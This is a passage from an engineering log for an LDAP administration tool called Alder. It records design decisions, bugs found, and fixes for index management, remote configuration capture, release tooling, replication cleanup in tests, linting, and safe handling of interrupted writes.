directory screen, found nothing, and wrote down that you were back in
`ldapmodify`.

- **Two endpoints, and no second way to write.** `GET /config/indexes` lists
  each backend and what it indexes; `POST /config/indexes/candidate` derives
  the change for one attribute. Both hand back the record the comparison
  already derived, and it goes through the same plan, the same LDIF and the
  same confirmation. Two ways to ask, one way to write, which is the rule
  that keeps `ChangeRecord` meaningful.

- **A backend is one that serves a naming context.** The configuration model
  calls a great many things a backend: on the harness 389 DS reports
  thirty-nine, of which one holds directory data and the rest are the ldbm
  machinery and one entry per default-index template. A panel listing all of
  them is a panel nobody reads. The filter is the server's own answer — the
  naming contexts the RootDSE advertises — rather than a list of names Alder
  carries, which is section 3 applied to a place that does not obviously look
  like a capability question. A backend that already holds indexes is kept
  whatever its name, so nothing the server is really indexing can vanish
  because Alder disagreed about what it is.

- **The refusal is a sentence, not a code.** `index_value_shared` is what the
  comparison put on the screen, and the audit read it there. The report
  carries both: the code to branch on, and the reason in words for the
  operator — an OpenLDAP value naming several attributes is a rewrite rather
  than a deletion, and an index 389 DS maintains for itself is not Alder's to
  take away. Proved on both servers: `l` and `st` on OpenLDAP share
  `olcDbIndex: l,st eq`, and nine of 389 DS's thirty-one are its own.

- **"Already indexed" is an answer, not a refusal.** Asking for an attribute
  the backend already indexes returns `exists`, so the screen can say so
  rather than showing an empty result that reads as a failure.

Proved end to end in a browser as well as in the suite: `title` indexed and
unindexed through the panel on the live OpenLDAP, twelve indexes before and
twelve after.

### 2026-09-28 — capturing the server you are not connected to (1.33)

The second UI audit's M1, and the other half of the index work. A
configuration snapshot exists to be compared against another server, and
Alder could only capture the one it was connected to — so the comparison an
operator actually wants, this replica against its primary, meant capturing
one, disconnecting, connecting to the other, and comparing. The audit
measured forty-six interactions before the drift was on screen, and lost its
first capture to the disconnect on the way. (1.31 stopped the bench being
cleared, which removed the loss; this removes the second connection.)

`POST /snapshots/capture/from` opens a connection to a directory the caller
names, reads its configuration, and closes it.

- **The allowlist applies, and that is the point worth testing.** An
  endpoint that dials outward without consulting `--allowed-targets` is a
  way around it: "capture from" would reach hosts "connect to" cannot. The
  check is the same one the connection screen goes through, before anything
  is dialled, and a conformance case holds an instance to it on both servers.
- **The credentials live for one request.** No session is opened on that
  server, nothing is stored, nothing is logged — verified by grepping the
  server's log after a capture — and the connection is closed however the
  request ends. The dialog says so above the password field rather than
  after it, because the person typing a production bind password is entitled
  to know first.
- **Reading only, and only the configuration.** Alder applies changes to the
  session's own directory and nowhere else. A schema or data snapshot of
  somewhere else would be a bigger promise — a subtree of arbitrary size read
  with someone else's credentials — and nothing asks for it yet.
- **The connection settings are read in one place.** `connConfigFrom` is
  shared with the connection handler, because two readings of the same
  settings is two places for the TLS rules to drift apart, and the rule that
  matters — a plaintext target is refused unless this Alder was started to
  permit it — lives in `ConnConfig.Validate`, which both go through.
- **The form does not pre-fill the host.** Everything usually shared between
  two servers in a pair is carried over — how they are reached, who you bind
  as — but a form pre-filled with the server you are on is one that captures
  the wrong thing when somebody hurries.

Measured after: connect, choose Configuration, capture the other server, five
fields, Compare. Against forty-six interactions and two connections.

### 2026-09-28 — release-please, the fourth wrong answer, and what to do instead

Four hypotheses about why release-please drops Alder's squash commits, four
refutations, each by the next release run. Written down in full because the
pattern of being confidently wrong is the useful part.

| # | The rule I wrote | What refuted it |
|---|---|---|
| 1 | An override block is ignored when the subject is a conventional commit | #155: non-conventional subject, correct block, dropped |
| 2 | `Release-As:` is read whatever the subject looks like | #149: the footer was ignored and the version never moved |
| 3 | A commit with git trailers and no override block is dropped | #160 and #161: no trailers, a block, dropped |
| 4 | Carriage returns in the message break the parse | Every commit in the repository has them, parsing or not |

The observations themselves are solid; only the explanations were wrong.
Across ten squashes the log says `could not be parsed` for six and nothing
for four, and the four that parsed are: `docs: … (#158)` with no block and no
trailers, and `A refusal says where to look (#136)`, `Password policy and
account state, read (#135)` and `Effective rights: asking the server (#133)`
— each a non-conventional subject, an override block, and **at least one line
of ordinary text after the closing marker**. Every commit lacking that last
property has been dropped.

So the convention, stated as a convention and not as a mechanism: **a squash
whose body carries an override block ends with a line of prose after
`END_COMMIT_OVERRIDE`, not with the marker and not with a git trailer.** It
has held four times out of four and failed none. I do not know why, I have
stopped guessing, and the next person should not treat it as understood.

What does not depend on any of it: **the release pull request is driven by
hand whenever the log shows a dropped commit.** Set
`.release-please-manifest.json`, write the `CHANGELOG.md` section from the
dropped commits' own override blocks, retitle the pull request, keep the
`autorelease: pending` label that release-please keys on, and merge. That is
how 1.30.0, 1.31.0 and 1.33.0 shipped, each with an accurate changelog, and
it takes about five minutes. The one-line check after every merge is
`gh run view <id> --log | grep "could not be parsed"`.

1.32 is a milestone number with no tag: the index door and the remote capture
reached a release together in 1.33.0.

### 2026-09-28 — the actual mechanism, read from release-please's source

Four hypotheses, four refutations, and then the obvious step: install the
tool and read it. `release-please/build/src/commit.js`:

```js
function preprocessCommitMessage(commit) {
    // look for 'BEGIN_COMMIT_OVERRIDE' section of pull request body
    if (commit.pullRequest) {
        const overrideMessage = (commit.pullRequest.body.split('BEGIN_COMMIT_OVERRIDE')[1] || '')
            .split('END_COMMIT_OVERRIDE')[0].trim();
        if (overrideMessage) return overrideMessage;
    }
    return commit.message;
}
```

Two things were backwards, and between them they account for every one of
the ten squashes since 1.19 — six dropped, four parsed, no exceptions.

- **The override block is read from the pull request body, not the commit
  message.** This repository's notes said the opposite and told the next
  person to pass the block with `--body-file` at merge time, which puts it
  somewhere the tool never looks. #140, #142 and #144 each carried a
  correct block in the squash message and got one changelog line from their
  subject, because the subject was a conventional commit and the fallback
  took it. #155, #160 and #161 did the same with a subject that is *not* a
  conventional commit, and were dropped entirely.

- **A bare mention of the marker in a pull request body hijacks the parse.**
  The split takes everything after the first occurrence, to the closing
  marker or to the end of the body, and returns it as the commit message.
  #141, #149, #154 and #156 each *described* the mechanism in prose, so
  their bodies were parsed as though the prose were a conventional commit,
  and all four were dropped — including the pull requests whose whole
  purpose was documenting this. Writing about the marker broke the thing
  being written about, four times, and each failure was read as new evidence
  for the wrong theory.

Verified against the record rather than asserted: the pull request bodies of
#133 and #136 contain a real block and both had every line reach the 1.26.0
changelog; #140, #158, #160 and #161 contain no marker at all; #141, #149,
#154 and #156 contain a mention with no closing marker. Predicted outcome
matches actual in all ten.

**So the rule is:** put the block in the pull request body. Never write the
marker in a body except as a real block — when a body must discuss it, break
the word. The commit message is free to contain anything, because only the
body is searched.

The four "shapes" recorded earlier today were correlations with no mechanism
behind them, and the convention derived from them — a line of prose after
the closing marker — was noise. It happened to correlate because the commits
that had it were the ones whose *pull requests* carried real blocks. Both
entries above it stand as a record of being wrong, which is the point of an
append-only log, but this is the entry to act on.

Reading the tool took about ten minutes and I should have done it four
hypotheses ago. The rule that produced those hypotheses — "check the log, do
not predict" — was right and insufficient: the logs said which commits were
dropped, never why, and no amount of staring at outcomes recovers a
one-function mechanism that is sitting in a file on disk.

### 2026-09-28 — the index panel asked every entry for the configuration

Found while measuring the audit's M6, and introduced by me in 1.32. The
index report is read by a query with no `enabled` gate, mounted in the entry
header, so **every entry view captured the whole configuration tree** —
including every ordinary person. Measured against the harness: 115 to 175ms
per view on 389 Directory Server, a directory round trip for an answer that
is "this is not a backend" on all but one entry in the tree.

Worse on a session with no configuration identity, which is the ordinary way
to run Alder against a directory whose `cn=config` you cannot read: the
request answers 400 every time, and 1.29's console logging — put there so
the next person finds a failure in ten seconds rather than four minutes —
fills with expected refusals. A log that cries wolf stops being read, which
is the same fault in a different place.

The comment above the query said it was "asked for only once a screen is
open on a configuration entry". It was not. A comment that describes what
the code was meant to do is worse than no comment: it is the thing a reader
checks instead of the code, and I wrote it while writing the code that
contradicts it.

Gated on `inConfigTree`, the same reading the editor uses to decide whether
an entry is configuration at all. Verified in a browser: zero requests on
`uid=user0001`, one on `olcDatabase={1}mdb,cn=config`, panel unchanged.

**M6 itself is not explained and remains open.** The audit's proposed cause —
forty multi-kilobyte values rendered at once — does not survive measurement:
`cn={0}core,cn=schema,cn=config` is 38KB over the wire in 7ms, 79 values
averaging 145 bytes, and expanding `cn=schema,cn=config` in the tree is 781
bytes in 36ms. Nothing there wedges a browser for three minutes. A render
loop would fit the symptoms better — a blocked main thread explains reads,
clicks and navigation all failing at once — but I have not reproduced it, so
that is a hypothesis and is written as one.

### 2026-09-28 — a comparison that the directory has moved past

The audit's M2. A comparison whose source is "the directory now" stops being
true the moment anything is applied, and the panel said nothing: the auditor
came back from a successful apply to a result still offering the three
indexes it had just created, and only found out by pressing Compare again on
a hunch. Re-applying would have been the obvious next move.

- **The result is kept, not thrown away.** It is the only record of what
  *else* differed, which is exactly what somebody halfway through fixing a
  drift wants beside the changeset — the same reason the bench survives a
  trip to another screen at all. It gains a line saying it predates the
  change, and a Compare again button in that line.
- **Marked from two places, because there are two ways to apply.** The
  changeset's `removeApplied` is where every staged change lands, and the
  review dialog's success is where every single change does — an unlock, an
  index, an ordinary edit. The snapshots screen never hears about either
  otherwise.
- **Conservative on purpose.** Any write makes "the directory now" older
  than it looks, so any applied change marks any comparison. A data edit
  cannot really change a configuration comparison, and saying so anyway
  costs one button; the opposite mistake costs an operator a duplicate
  write.

Proved in a browser on the audit's own path: compare, leave, index an
attribute through the panel, come back — the banner is there with its
button, and the harness went back to twelve indexes afterwards.

### 2026-09-28 — the same drift, reported twice, in two voices

The audit's M5. A configuration comparison reports the objects that differ
and the settings that differ, and an object that is wholly added produces
both. The auditor read

    index / alderTeam / eq, sub / 1 setting / Alder can create this

near the top and, lower down, about the same drift:

    olcDbIndex / performance / alderTeam / Reported only
    compared as text: nothing here parses this value

Alder plainly did parse it: it split the value into an attribute and a
coverage list and wrote the change from it. The second row is the same fact
in a voice that contradicts the first, and it invites the reader to doubt
the actionable one.

The rule is narrow on purpose: a setting is folded away only when its object
is **wholly added or wholly removed**, because then the object row already
says what is happening and carries the change. An object that exists on both
sides keeps its setting rows — there they are the only place the particular
difference is legible, and hiding them would hide the answer.

Not silently shorter, either: the count beside the list says how many
settings belong to an object above. A number that drops without explanation
is a reader wondering what was kept from them.

Measured on a real replica-against-primary comparison rather than a fixture:
six of seventeen setting rows were duplicates — the ppolicy overlay's, not
an index at all, so the shape is general.

### 2026-09-28 — the verdict did not cover the attribute it was opened about

A UI audit opened the effective-rights verdict on a locked account to find
out who could clear the lock. The verdict listed sixty-one attributes and
`nsAccountLock` was not one of them. The audit's diagnosis was that the list
came from the object classes' permitted attributes; that was wrong, and the
wrong diagnosis is worth recording because it would have sent the fix into
the schema code.

The list is whatever the rights search asks the server about, and it asked
for `*`. In LDAP `*` is *user* attributes. An account lock is operational,
so 389 DS was never asked and correctly never answered. Asking for `+` as
well takes the answer from 61 attributes to 141, `nsAccountLock` among them.

One character of cause, and a second decision behind it: 141 rows in
alphabetical order starting at `aci` is not an answer a person can read, so
the attributes the entry **actually holds** are listed first. That costs
nothing to know — the rights response carries the entry as well as the
rights, so the same reply says which of the 141 are populated. It travels
as `present` on each attribute right, driver through API to the UI, because
the server is the one that knows and the browser must not guess by
re-reading the entry.

Proved on the harness rather than in a unit test. A unit test here asserts
against the answer this code invents; the assertion that matters is against
389 DS's own, and it was shown to fail when the `+` is taken back out.

### 2026-09-28 — "which of these accounts cannot log in", in one interaction

The same audit found the Users view was two hundred rows with no filter and
no account state, on the screen whose entire job is listing accounts.

Three choices worth recording.

The filter narrows **what has been fetched** and never re-runs the search.
A box that re-queried would be a different and slower feature, and it would
inherit the page limit anyway. What it must not do is let that go unsaid:
the count reads "1 of 200 entries", and an empty result says *"None of the
200 entries on this page matches …"* with the caveat about the limit, rather
than the view's ordinary "no users under this suffix". A filter that
silently searches less than the directory holds is how somebody concludes
an account does not exist.

The lock indicator is a badge beside the name, not the State column the
audit asked for. A column is off the right edge of a 1280px laptop once
four attributes are chosen, and "this account cannot log in" is not a fact
to put behind a horizontal scrollbar.

The badge is searchable as the word `locked`. The attribute values behind it
are `true` and a generalised timestamp, which nobody would think to type, so
without this the badge answers the question only for rows already on screen.
With it, the task the audit measured is: type six letters.

`looksLocked` moved from `features/policy` to `lib/locked` for this — a
component must not import a feature — and the lock attributes joined the
Users search's `alwaysFetch`, so the badge costs no extra request. Both
spellings, `pwdAccountLockedTime` and `nsAccountLock`, because a view does
not know which server it is looking at.

### 2026-09-28 — two of the audit's eight findings were not real

Checked before being fixed, which is the only order that works.

Finding 7 said eight policy rows printed a label and an attribute name with
nothing between them. `/policy` returns all twenty-one settings with their
values, and the rendered DOM reads `minimum length 8 pwdminlength`. It is
the same accessibility-tree artifact the audit itself had already documented
for six "unnamed" rows: the reader dropped the value node. No code change.

Finding 4 said the jump palette resolved a DN but would not run a search for
a name. Retried against the same harness, the palette's suggestion lands on
the search screen with `filter`, `base` and `scope` in the URL and the search
**runs** — "1 entry in 37ms". Either it was fixed between the run and now
without being recorded, or the audit saw a stale build.

Both are recorded in the report rather than deleted from it. A finding that
quietly disappears is indistinguishable from one that was never real, and
the next audit would find them again. The rule they produce is already in
that report's evidence section and is worth repeating here: a claim about
what is on screen is read off the DOM, not off the accessibility tree.

### 2026-09-28 — the fastest thing in the application, finally advertised

The last open finding of the 2026-09-27 audit. The jump palette answers
"open this DN" and "find this name" in one keystroke, and the auditor found
it **by guessing** — after clicking down the tree to reach an entry whose DN
was already on their clipboard. A keystroke with no affordance is a feature
only its author has.

It is a button shaped like the field it opens, not an icon. An icon teaches
nothing and has to be hovered to find out what it is; a box reading "Jump
to…" teaches the gesture, which is *type what you are looking for*. The key
is printed on it, because the point of advertising a shortcut is that the
second visit costs no click.

`⌘K` on Apple platforms and `Ctrl K` everywhere else, read from the
platform rather than picked as a house style: a hint naming the wrong key
teaches a gesture that does nothing, and the reader concludes the feature
is broken rather than the label. An unreadable platform falls through to
`Ctrl`, which is right everywhere except a Mac that reports nothing.

The palette's open state moved to the caller, because there are now two
ways in. The shortcut stays inside the palette — it belongs to the thing it
opens — and takes `open` in its dependency list, without which the button
and the keystroke disagree about what is open after the first toggle.

**A bug worth recording, because the tooling should have caught it and
cannot.** The lifted state went in below the two early returns that render
the connection screen and the loading spinner, so the hook count changed
between renders and React threw #310 on a session that was already
connected. `web/` has **no ESLint** — no config, no script, and CI runs only
`typecheck` and `test`. `react-hooks/rules-of-hooks` would have caught this
in a second. There is even an `// eslint-disable-next-line
react-hooks/exhaustive-deps` in `app.tsx` suppressing a rule that never
runs. Adding ESLint is a dependency decision and has not been taken.

### 2026-09-28 — the overview redesign, submitted twice

A pull request implementing an overview redesign was opened against a merge
base from the day before, and closed rather than merged: #145 had already
landed that redesign, and what remained of the diff against `main` was
mostly a revert of #154, which fixed faults found in it.

It re-added the hard-coded green dot labelled "Live directory session" —
deleting, to make room, the comment explaining why there is no status light
there. The dot reads nothing: not the health store, not the session. It
cannot say anything but "live", including while the header two inches away
says the directory is not answering. It also replaced the read-only versus
read-write line, which is the one thing this panel can honestly know from
what it holds.

Also in it: `Capabilities 3/4`, a score over four capabilities picked by
hand, on a page whose whole argument is that capabilities are branched on
individually and never ranked.

Three things from it were worth keeping and were taken: `flex-wrap` on the
hero, which does not wrap at narrow widths today; `screen-kicker` in place
of the same utilities written out longhand, the overview being the last
screen not using the shared class; and headings over the two groups of
cards, which is a real improvement on a page this long.

### 2026-09-29 — the schema definition that came back

A UI-only pull request failed the conformance suite. The diff touched
`web/` and `docs/` and nothing else; `main` had passed the same job forty
minutes earlier on byte-identical Go with digest-pinned images. So the
failure was worth understanding rather than re-running.

`TestOnePackageIsPromotedToBothServers` seeds one of its three changes on
the second server and expects to be told "one already satisfied, two
ready". It was told two were already satisfied. The definition it had not
seeded — `alderPackProofClass` — was in 389 DS's schema before the test
began, left by an earlier test whose cleanup had deleted it.

**The cleanup had worked.** That was the part that took the longest to
believe. Alder deleted the class, read the schema back on a live search,
and counted 1026 attribute types with the definition absent — correctly.
An `ldapsearch` against the same container moments later counted 1027 with
the definition present.

It is not a caching bug and not an Alder bug. Reproduced with no Alder in
the picture at all:

    delete the class with ldapmodify   -> present: 0
    wait sixty seconds                  -> present: 0
    add one unrelated entry             -> present: 1

**389 DS reconciles schema at the start of a replication session, and the
supplier adopts definitions its consumer has and it lacks.** Schema is
pushed supplier to consumer and deletions are not part of that push, so
the consumer keeps every definition any test ever created. The next write
to a replicated suffix — any write, by anything — hands them back to the
supplier. The harness has run four servers since replication went in, and
this has been latent ever since: whether a run passed depended on whether
a replicated write happened between one test's cleanup and the next test's
read.

The fix is `purgeSchemaDefinitions`, which deletes on the consumer as well
as the supplier and then **reads both back**. Four cleanup helpers, in
four files, now go through it.

Order is the trick, and the first version had it backwards. Deleting on
the consumer first leaves the supplier holding the definition, and a
session in that window hands it straight back — CI said so, in the words
the new check exists to produce: *"389ds-replica: objectClass … survived
its delete on cn=schema"*. Supplier first is stable, because the push
only ever adds: with the supplier clean there is nothing to restore the
consumer's copy and nothing to learn back. A session can still interleave
anywhere, so the purge retries until both sides read clean and gives up
loudly rather than looping.

Two smaller decisions inside it. A cleanup that cannot fail is a cleanup
nobody can trust, so anything other than "the definition is not there"
fails the test that leaked, at the point it leaked, instead of surfacing
three tests later as an inexplicable "already satisfied". And the server
that needs this is named by a capability, `learnsSchemaFromConsumer`, not
by vendor: OpenLDAP keeps schema in `cn=config`, which this harness does
not replicate, so it has nothing to learn back.

Proved both ways. With the consumer cleanup on, the suite is green and
both 389 DS instances hold none of the disposable definitions afterwards.
With it off, the suite fails and both hold all of them.

**Correction, same day.** The paragraph above says anything other than
"the definition is not there" fails the test. That was too strict and it
failed CI on the next pull request. 389 DS answers Unwilling To Perform
for a definition still in use, and in a replicated topology "in use" is a
moving target: between deleting the class on the supplier and deleting
the attribute type it names, a replication session can re-learn that
class from the consumer, and the attribute is in use again. The next pass
— class now gone from both sides, nothing left to learn it back from —
succeeds.

So the read is the arbiter and a refusal is only evidence. A pass that
ends with both sides clean has done its job whatever it was told along
the way; a definition still present after three passes fails the test,
and the last refusal is quoted in the message because it is usually the
reason. The rule the original paragraph was reaching for survives intact:
a cleanup still cannot pass while the state it was meant to remove is
still there.

### 2026-09-29 — ESLint in web/, and what it is allowed to say

Added on request, after its absence cost a blank page. A `useState` went
in below the two early returns that render the connection screen and the
loading spinner; the hook count changed between renders and React threw
#310 at anyone with a live session. `tsc` was happy with it, the unit
tests render components that never reach that path, and the browser was
the first thing to notice. The rule that catches it in a second —
`react-hooks/rules-of-hooks` — had no linter to run in. There was even an
`eslint-disable-next-line` in `app.tsx` suppressing a rule that did not
exist.

Four packages: `eslint`, `@eslint/js`, `typescript-eslint`,
`eslint-plugin-react-hooks`. Not `eslint-plugin-react-refresh`, which
guards a development-server convenience rather than anything that can
reach a user.

**The rules are named one at a time rather than spread from the plugin's
recommended set.** Version 7 of the hooks plugin also ships the React
Compiler rules, and they report fourteen further sites here — thirteen
`set-state-in-effect` and one `static-components`. Those are not noise
and are not dismissed: several are the kind of effect that can drive a
render loop, and a render loop is still an open question in this product,
because the wedge finding 3 of the 2026-09-27 audit describes has never
been reproduced. Reviewing fourteen effects is its own piece of work, and
doing it under a linter that fails the build meanwhile is how it would
get done badly. They are recorded here so the next session finds them
rather than rediscovers them.

Not type-aware linting either. The type-checked configurations want a
program per run, roughly doubling what CI spends on the frontend, to find
what `tsc --noEmit` already finds in a step that already exists.

`--max-warnings 0`, because a warning nobody has to fix is a warning that
accumulates until the number is the point and the findings are not. That
means the repository had to start at zero, and it did not quite: two
things needed settling first. `no-control-regex` fires on
`lib/display.ts`, where matching control characters is the entire purpose
of the module, so it carries an inline exemption with the reason written
next to it. And `exhaustive-deps` found a real one in `create-entry.tsx`
on day one: `must` and `may` were rebuilt with `?? []` on every render, so
the effect below them ran every render and the `useMemo` beneath memoised
nothing.

Style rules were not added. This repository has a voice, formatting
arguments are noise, and the value of a linter here is the handful of
rules that catch what neither the compiler nor the tests can.

Proved rather than assumed: with the original bug put back exactly where
it was, `tsc --noEmit` says nothing and `eslint` says *"React Hook
'useState' is called conditionally … Did you accidentally call a React
Hook after an early return?"*

### 2026-09-29 — the fourteen React Compiler findings, reviewed

The follow-up the ESLint entry above promised. The question behind it was
whether any of them explained the wedge in finding 3 of the 2026-09-27
audit, which has never been reproduced.

**They do not, and the reasoning is short enough to check.** A
`setState` in an effect can only loop if it changes something the effect
depends on. Three of the thirteen do, and all three are guarded:

- `changeset.tsx` sets `pendingCheck`, which is in its own dependency
  list — to `false`, behind `if (pendingCheck)`. One pass.
- `create-entry.tsx` sets `rdnAttr`, which is in its own dependency list
  — behind `if (rdnAttr === "")`, to `must[0]`, a required attribute's
  name. It would loop only if an attribute were named the empty string.
- `objects.tsx` sets `base`, which is in its own dependency list — behind
  `if (!namingContexts.includes(base))`, to the first naming context.
  That value is then in the list, so the guard is false next time. On a
  server publishing no naming context it sets `""` to `""`, and React
  stops at a state that has not changed.

The other ten set state that does not appear in their own dependencies,
so they cannot re-trigger themselves at all. **The wedge is still
unexplained**, and this rules out the most promising place it was not.

Two were worth fixing anyway, and both are real:

- `changeset.tsx` depended on the whole object `useMutation` returns,
  which is rebuilt on every render — so that effect ran on every render.
  The guard made it harmless, which is why nobody noticed, but a
  dependency list naming something rebuilt every time says nothing. It
  depends on `mutate` now, destructured, which is the form
  `exhaustive-deps` can see is stable.
- `tree.tsx` returned a new `Set` from its updater every time, so
  selecting an entry that was already revealed re-rendered the whole tree
  to arrive at the state it was already in. It returns the set it was
  given when there is nothing to add. That behaviour is an identity, which
  no rendered output shows, so the logic moved into `revealing()` where a
  test can assert it — and the test was shown to fail when the identity
  check is removed.

The remaining twelve stay as they are. Eleven are the same two patterns:
reset this dialog's fields when it opens, and copy a URL parameter into
the box that edits it. React would rather the first were a `key` and the
second were derived during render, and rewriting twelve working
components to satisfy that is a large change with real regression risk
and nothing a user would see. The twelfth, `static-components` in
`tree.tsx`, is **a false positive**: `iconFor` returns one of five
existing lucide components, and never creates one.

So the rules stay off, with this entry as the reason rather than an
omission. If they are ever turned on, the twelve above are the work, and
eleven of them are mechanical.

### 2026-09-30 — a session that survives losing its connection

Part (b) of finding 3 of the 2026-09-27 audit, which has sat half closed
since 1.29: the header learned to say the directory was not answering, but
nothing re-dialled, so the cure was still for the operator to disconnect
and connect again. The trigger was never reproduced and is still not
reproduced. What changes is that losing a connection stops being the
operator's problem.

**Reads are repeated; writes are not.** A search changes nothing, so
running it again after the socket is rebuilt gives the same answer. A
write is the opposite: if the connection dies after the request went out,
the server may have applied it and nothing the client can see says which.
Repeating it would be a second change nobody confirmed, in a product whose
whole argument is that no modification reaches a directory without being
previewed and confirmed exactly once. So an interrupted write returns
`ErrWriteOutcomeUnknown`, which says the outcome is unknown, says Alder
will not send it again, and tells the reader to look at the entry. It does
not say the change failed, because that is not known either.

There is a distinction inside that rule worth stating, because it is what
makes the feature useful rather than merely safe: reconnecting *before* a
write, on a link already known to be broken, is a first attempt and is
allowed. Re-sending a write that actually failed in flight is not, ever.
Without the first half, the operation after any wedge would always fail.

**A paged search is the one read that is not repeated.** The paging cookie
belongs to the connection that issued it. Presenting it to a new
connection asks the server for a page it never handed out: the honest
outcome is an error and the dangerous one is a *different* page, which the
caller would splice onto the first and never know. A first page may be
retried; a continuation fails with a message telling the operator to run
the search again.

**The two connections recover separately, each as itself.** The data
identity and the configuration identity are different rights on purpose. A
reconnect that re-bound one as the other would silently change what the
session may do, in whichever direction is worse. Each link carries the
identity that binds it, and each fails and recovers alone.

**Classification is narrower than it looks, and then wider.** Only
`ErrorNetwork` means the socket is gone. go-ldap numbers its own
conditions from 200 in the same field as the protocol's result codes, and
201 is a filter this code failed to compile while 206 is an empty password
it refused to send -- reconnecting on those would turn a clear fault here
into a mysterious one that also reconnects. 204 and 205 mean the stream is
out of step with itself: the connection is finished, but that is not a
statement about whether the operation happened, so the link is retired and
nothing is retried.

Wider, because the error is not always enough. When go-ldap's reader
goroutine loses the socket it stores
`fmt.Errorf("unable to read LDAP response packet: %s", err)` and hands
*that* to the waiting request: a plain error, formatted with `%s`, with no
result code to read and no wrapped cause to unwrap. Which form arrives is
a race between the reader and the caller. The connection itself knows --
`IsClosing` is set by the time that error is delivered -- so the
classification asks the connection as well as the error, and must do so
before anything is closed, since a closed connection reports itself
closing whatever went wrong.

That gap was found by the conformance suite rather than shipped: OpenLDAP
produced the plain form on the first run of the configuration-connection
proof. Measured afterwards, the version without the `IsClosing` signal
fails about one run in six; with it, eight runs in a row are green.

**Capabilities are not re-derived after a reconnect.** They are read once,
at connect, and the UI branches on them. Re-reading them mid-request would
let what the interface offers change underneath somebody between two
clicks, which is worse than facts that are slightly old. A server that
restarts with different capabilities is a reconnect that should have been
a new session, and the operator can make one.

**The cut is a TCP proxy, in the conformance suite.** Restarting 389 DS
takes most of a minute and leaves the rest of the suite waiting for
replication to settle; a proxy severs the socket immediately, does it to
one session, and leaves every other test's server alone. What reaches the
client is the same either way. The certificate is still verified through
it -- the harness certificate is issued for localhost and the proxy
listens on localhost -- because a recovery proof that turned verification
off would not show that the reconnect verifies either.

The proxy also counts connections, which is what makes "the write was not
repeated" an assertion rather than a hope. A retry cannot reuse the socket
it just lost, so it has to dial, and dialling is visible even though the
traffic is not. The first version of that test only checked the error, and
a deliberately retrying driver made it *skip* rather than fail -- the
retry succeeded, `Apply` returned nil, and the test read that as "the
write landed before the cut". Counting connections kills that mutant on
both servers.

**Found reviewing the above before merging it.** Once the session object
exists, reading the RootDSE goes through `searchLocked`, which may now
replace a connection that fails underneath it — so by the time Connect's
later error paths run, the session can be holding a different connection
than the local variable those paths were closing. The replacement leaked.
Connect closes through the session from that point on. A narrow window,
and not covered by a test: triggering it needs a transport failure during
the RootDSE read whose retry succeeds, followed by a later step failing,
which the proxy cannot arrange without more machinery than the bug is
worth. The fix is three lines and the reasoning is written beside them.

### 2026-10-02 — an ambiguous write, told apart from a failure

1.35 taught the driver to refuse to repeat a change whose connection died
in flight. It returned a sentinel saying the outcome was unknown — and
then nothing above the driver knew what to do with it, so the sentinel
never left the driver. Two consequences, both found by reading the code
rather than by anything failing:

The single-change path wraps the LDAP error inside the sentinel, and
`fail()` matched the inner one first. An ambiguous write was reported as
*"The directory did not answer"*, 502 `upstream`.

Worse, the changeset path records each record as `applied: true/false`.
An ambiguous write landed in the `false` branch with an error beside it,
which tells the operator the change did **not** happen. That is a claim
Alder cannot support, in the one place where being wrong leads directly
to somebody applying the change a second time. 1.35 introduced it.

**Four states, because any three of them collapse a lie.** Applied and
not-applied are the easy pair. *Conflicted* — the entry is there and
holds something else — must not be offered for re-apply, because the
change was reviewed against a directory that no longer exists.
*Undeterminable* is the one a boolean can never carry: a password is
never readable, so no amount of looking will settle it, and an entry the
bind may write but not read is the same problem.

**409, not 502.** A 502 is what proxies, clients and retry middleware are
built to try again, and an automatically repeated ambiguous write is the
exact accident the driver refuses to cause. Nothing retries a 409 by
reflex, so a client that has never heard of `write_outcome_unknown` still
does the right thing.

**No new state is stored anywhere.** The verdict is computed on demand by
reading the directory, which is the only source that can be trusted about
it, and the only one that cannot drift. v1 keeps no database and no
persisted audit log, and this does not start one.

**`internal/outcome` cannot write.** Its whole interface with a directory
is one `Read`. That is deliberate and tested: the thing this code must
never grow is the ability to put the change right by itself.

Comparison reuses the directory's own equality rules, through the same
keyer `internal/plan` uses. Comparing bytes would report `Platform` and
`platform` as a difference and send somebody to look at a change that was
applied exactly as asked.

**The endpoint, same release.** `POST /changes/outcome` takes the change
whose outcome was never confirmed and answers it by reading. Three
properties are worth stating because each could be undone by a plausible
refactor, and each is now pinned by a test shown to fail without it.

It is **not** behind the read-only check. It reads, and the moment an
operator most needs to know whether a change landed is the worst possible
moment to tell them to reconnect as somebody who can write.

`resolvable` is true for `not_applied` and nothing else. It is a flag, not
a change to resend: even when the answer is "no, it did not land", the
change is made again the ordinary way, planned against the directory as it
is now. A review that happened before the interruption was a review of a
directory that may since have moved.

The schema is read so values compare by the directory's own equality
rules, and a schema that cannot be read does not fail the answer — the
stricter byte comparison stands instead, which can only over-report a
difference, never hide one.

**The interface, and a hole the first pass left (same release).** The panel
for an interrupted change is not an error note and deliberately does not
look like one: "the directory refused this change" is false when the
directory may never have been asked, and a reader who believes it will
make the change again. It says the change may already have been applied,
offers one button that *reads* -- "Check the directory. Reads the entry.
Changes nothing." -- and offers no way to resend. Where the check finds
the change did not land, the route back is the ordinary one, from the
entry, with a fresh plan and a fresh look at the LDIF.

The first pass wired that into the single-change dialog only, and the
changeset path was the worse of the two bugs. Three things were still
wrong there: the row drew a red cross, which says it did not happen; the
heading said **"Nothing was applied"**, which is exactly the false claim;
and the per-outcome error body still carried `upstream`, so a client
reading the error rather than the new `state` was told the directory
failed. All three are fixed, and the heading now reads "Stopped at change
N, whose outcome is unknown."

**Driving it in a browser found something worth keeping.** The ambiguous
case is much rarer through the interface than through the API, because
the apply path re-reads the baseline first and *that* read absorbs the
dead connection and recovers -- so the write goes out on a connection
that works. Reaching the panel on purpose took cutting repeatedly until
a cut landed in the window between the read and the write. The feature
matters anyway: rare is not never, and the operator who hits it is the
one who most needs to be told the truth.

Proved end to end against a live 389 DS: cut, apply, `409
write_outcome_unknown`; ask, `not_applied`; and the directory agrees --
the entry was still there. Then the same through the interface, on a
genuinely interrupted changeset.

### 2026-10-10 — the toolchain had stopped receiving security fixes

An audit of the actual state of the project, rather than the state it was
remembered in, found the code healthy and the toolchain not. 1.36.0 was
built on go1.25.14, which is the last release of the 1.25 line: Go supports
the two newest major versions, and 1.27 had shipped. govulncheck found eight
standard-library vulnerabilities the code reaches -- HTTP/2 and HTTP/1
connection desynchronisation, a TLS ECH check, a MIME header limit --
mostly through the command-line client's HTTP calls. All fixed in 1.27.2,
none of them ever to be fixed in 1.25. Nothing had flagged it: Dependabot
